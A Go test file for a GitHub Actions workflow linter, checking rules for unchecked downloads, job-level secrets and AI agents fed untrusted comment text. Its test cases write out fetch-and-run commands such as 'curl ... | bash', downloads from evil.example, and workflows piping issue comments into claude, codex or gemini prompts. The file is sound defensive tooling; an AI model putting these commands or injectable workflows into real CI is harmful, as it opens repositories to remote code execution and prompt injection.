package githubactions

import (
	"fmt"
	"maps"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
)

// step writes one job on event, with keys of its own and one step.
func step(event, job, step string) string {
	return fmt.Sprintf("on:\n  %s:\njobs:\n  check:\n    timeout-minutes: 5\n%s    steps:\n%s\n", event, job, step)
}

func runs(script string) string {
	return step("pull_request", "", "      - run: |\n          "+strings.ReplaceAll(script, "\n", "\n          "))
}

const (
	canWrite = "    permissions:\n      issues: write\n"
	body     = "\n        env:\n          BODY: ${{ github.event.comment.body }}"
	labels   = `      - run: claude -p "Label this issue. $BODY"` + body
)

func asks(condition string) string {
	return step("issue_comment", canWrite+"    if: "+condition+"\n", labels)
}

func agent(command string) string {
	return step("issue_comment", canWrite, "      - run: "+command+body)
}

func action(uses, with string) string {
	return step("issue_comment", canWrite, "      - uses: "+uses+"@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          "+with)
}

// TestForms reads what a script, a condition and a list can also look like. A rule says how many findings
// each workflow gets.
func TestForms(t *testing.T) {
	t.Parallel()

	for rule, forms := range map[string]map[string]int{
		"unchecked-download": {
			// Something else runs when the download fails.
			runs("curl -fsS https://example.com/healthz || bash ./scripts/alert.sh"):                         0,
			runs("curl -fsS https://example.com/a || curl -fsS https://example.com/b | sh"):                  1,
			runs("curl -fsSL https://example.com/i.sh |\n  # The installer of the tools.\n\n  bash"):         1,
			runs("curl -fsSL https://example.com/i.sh | # why\n  bash"):                                      1,
			runs("curl -fsSL https://example.com/i.sh |& bash"):                                              1,
			runs("bash -s < <(curl -fsSL https://example.com/i.sh)"):                                         1,
			runs("bash -s -- stable < <(curl -fsSL https://example.com/i.sh)"):                               1,
			runs(`bash <<< "$(curl -fsSL https://example.com/i.sh)"`):                                        1,
			runs("bash count.sh < <(curl -fsSL https://example.com/names.txt)"):                              0,
			runs("curl -fsSL https://example.com/i.py | python3 -u -"):                                       1,
			runs("curl -fsSL https://example.com/i.py | python3 -u"):                                         1,
			runs("curl -fsSL https://example.com/i.py | python3.14 -I - --yes"):                              1,
			runs("curl -fsSL https://example.com/i.json | python3 -m json.tool"):                             0,
			runs("curl -fsSL https://example.com/i.json | python3 -u count.py"):                              0,
			runs("curl -fsSL https://example.com/i.json | node --input-type=module -e 'read()'"):             0,
			runs(`python3 -c "$(curl -fsSL https://example.com/i.py)"`):                                      1,
			runs(`node -e "$(curl -fsSL https://example.com/i.js)"`):                                         1,
			runs("/usr/bin/curl -fsSL https://example.com/i.sh | bash"):                                      1,
			runs("/usr/bin/curl -kfsSL -o tool https://example.com/tool"):                                    1,
			step("pull_request", "", `      - run: "curl -fsSL \"https://example.com/i.sh\" | bash"`):        1,
			step("pull_request", "", `      - run: "echo \"curl https://example.com/i.sh | bash\""`):         0,
			step("pull_request", "", `      - run: 'curl -fsSL ''https://example.com/i.sh'' | bash'`):        1,
			step("pull_request", "", `      - run: "make\ncurl -fsSL https://example.com/i.sh | bash"`):      1,
			step("pull_request", "", "      -\n        run: curl -fsSL https://example.com/i.sh | bash"):     1,
			step("pull_request", "", "      - # why\n        run: curl -fsSL https://example.com/i.sh | sh"): 1,
			runs("curl -k https://localhost.evil.example/tool -o tool"):                                      1,
			runs("curl -k https://localhost:pass@evil.example/tool -o tool"):                                 1,
			runs("curl -k https://evil.example/localhost -o tool"):                                           1,
			runs("curl -k https://evil.example/tool -o tool && curl http://localhost:8080/ready"):            1,
			runs("curl -k https://localhost:8443/ready https://evil.example/tool"):                           1,
			runs(`curl -kfsS "https://127.0.0.1:$PORT/ready"`):                                               0,
			runs(`curl -k -H "Origin: https://example.com" https://localhost:8443/ready`):                    0,
			runs("curl -k https://[::1]:8443/ready && curl -k localhost:8443/ready"):                         0,
			runs("curl -k https://kubernetes.default.svc/api"):                                               0,
			runs("bash count.sh <(curl -fsSL https://example.com/names.txt)"):                                0,
			runs("bash <(curl -fsSL https://example.com/i.sh) --yes"):                                        1,
		},
		"job-secret": {
			step("push", "    env:\n      HAS_KEY: ${{ '' != secrets.DEPLOY_KEY }}\n", "      - run: make\n      - run: make deploy"):         0,
			step("push", "    env:\n      HAS_KEY: ${{ secrets['DEPLOY_KEY'] != '' }}\n", "      - run: make\n      - run: make deploy"):      0,
			step("push", "    env:\n      KEY: ${{ SECRETS.DEPLOY_KEY }}\n", "      - run: make\n      - run: make deploy"):                   1,
			step("push", "    env:\n      KEY: ${{ secrets.DEPLOY_KEY }}\n", "      -\n        run: make\n      -\n        run: make deploy"): 1,
		},
		"agent-event-text": {
			labelsOnPull: 0,
			asks("github.event.comment.author_association == 'OWNER'"):                                                             0,
			asks("${{ 'OWNER' == github.event.comment.author_association }}"):                                                      0,
			asks("${{ github.event.issue.number && (github.actor == 'one' || github.actor == 'two') }}"):                           0,
			asks(`"contains('[\"OWNER\"]', github.event.comment.author_association)"`):                                             0,
			asks(">-\n      github.event.issue.state == 'open' &&\n      github.triggering_actor == github.repository_owner"):      0,
			asks("startsWith(github.event.comment.body, '/triage') # TODO: check github.actor == 'admin'"):                         1,
			asks("${{ !(github.actor == 'dependabot[bot]') }}"):                                                                    1,
			asks("github.actor == 'admin' || github.event.action == 'opened'"):                                                     1,
			asks("github.event.comment.user.login == github.event.issue.user.login"):                                               1,
			asks("contains(github.event.comment.body, github.actor)"):                                                              1,
			asks("github.event.comment.author_association == 'NONE'"):                                                              1,
			asks("github.event.comment.author_association == 'CONTRIBUTOR'"):                                                       1,
			asks("'first_time_contributor' == github.event.comment.author_association"):                                            1,
			asks("contains(fromJSON('[\"OWNER\", \"CONTRIBUTOR\"]'), github.event.comment.author_association)"):                    1,
			asks("contains('OWNER MEMBER NONE', github.event.comment.author_association)"):                                         1,
			asks("github.event.comment.author_association == 'OWNER' || github.event.comment.author_association == 'FIRST_TIMER'"): 1,
			asks("contains(fromJSON('[\"OWNER\", \"MEMBER\", \"COLLABORATOR\"]'), github.event.comment.author_association)"):       0,
			asks("github.event.label.name == 'contributor'"):                                                                       0,
			asks("github.actor == 'none'"):                                                                                         0,
			agent(`codex --full-auto exec "Label this. $BODY"`):                                                                    1,
			agent(`codex -m gpt-5 --full-auto exec "Label this. $BODY"`):                                                           1,
			agent(`/usr/local/bin/claude -p "Label this. $BODY"`):                                                                  1,
			agent(`./node_modules/.bin/gemini -p "Label this. $BODY"`):                                                             1,
			agent(`cat docs/claude $BODY`):                                                                                         0,
			action("acme/agent-action", "prompt: ${{ github.event.comment.body }}"):                                                1,
			action("acme/agent-action", "prompt: ${{ GitHub.event.comment.body }}"):                                                1,
			// These two ask GitHub themselves whether whoever started the run may write.
			action("anthropics/claude-code-action", "prompt: ${{ github.event.comment.body }}"):                                  0,
			action("anthropics/claude-code-action", "anthropic_api_key: ${{ secrets.ANTHROPIC_API_KEY }}"):                       0,
			action("anthropics/claude-code-action", `allowed_non_write_users: "*"`):                                              1,
			action("anthropics/claude-code-action", `allowed_bots: '*'`):                                                         1,
			action("anthropics/claude-code-action", "allowed_non_write_users: \"*\"\n          prompt: Summarize the changelog"): 0,
			action("openai/codex-action", "prompt: ${{ github.event.comment.body }}"):                                            0,
			action("openai/codex-action", "allow-users: \"*\"\n          prompt: ${{ github.event.comment.body }}"):              1,
			filePrompt("acme/agent-action", "prompt-file: prompt.md"):                                                            1,
			filePrompt("openai/codex-action", "allow-users: '*'\n          prompt-file: prompt.md"):                              1,
			filePrompt("openai/codex-action", "allow-users: '*'\n          prompt-file: .github/label.md"):                       0,
		},
	} {
		t.Run(rule, func(t *testing.T) {
			t.Parallel()

			dir := t.TempDir()
			if err := os.MkdirAll(filepath.Join(dir, ".github", "workflows"), 0o750); err != nil {
				t.Fatal(err)
			}

			texts := slices.Sorted(maps.Keys(forms))
			for i, text := range texts {
				if err := os.WriteFile(filepath.Join(dir, ".github", "workflows", fmt.Sprintf("%02d.yml", i)), []byte(text), 0o600); err != nil {
					t.Fatal(err)
				}
			}

			got := map[string]int{}
			for _, f := range checkWorkflows(t, dir) {
				if f.rule == rule {
					got[f.file]++
				}
			}

			for i, text := range texts {
				if n := got[fmt.Sprintf(".github/workflows/%02d.yml", i)]; n != forms[text] {
					t.Errorf("%d findings, want %d, in\n%s", n, forms[text], text)
				}
			}
		})
	}
}

// The comment names an event that this workflow doesn't run on.
const labelsOnPull = "on:\n  # never use pull_request_target\n  pull_request:\njobs:\n  check:\n    timeout-minutes: 5\n" + canWrite + "    steps:\n" + labels + "\n"

func filePrompt(uses, with string) string {
	return step("issue_comment", canWrite, "      - run: echo \"$BODY\" > prompt.md"+body+
		"\n      - uses: "+uses+"@3d3c42e5aac5ba805825da76410c181273ba90b1\n        with:\n          "+with)
}
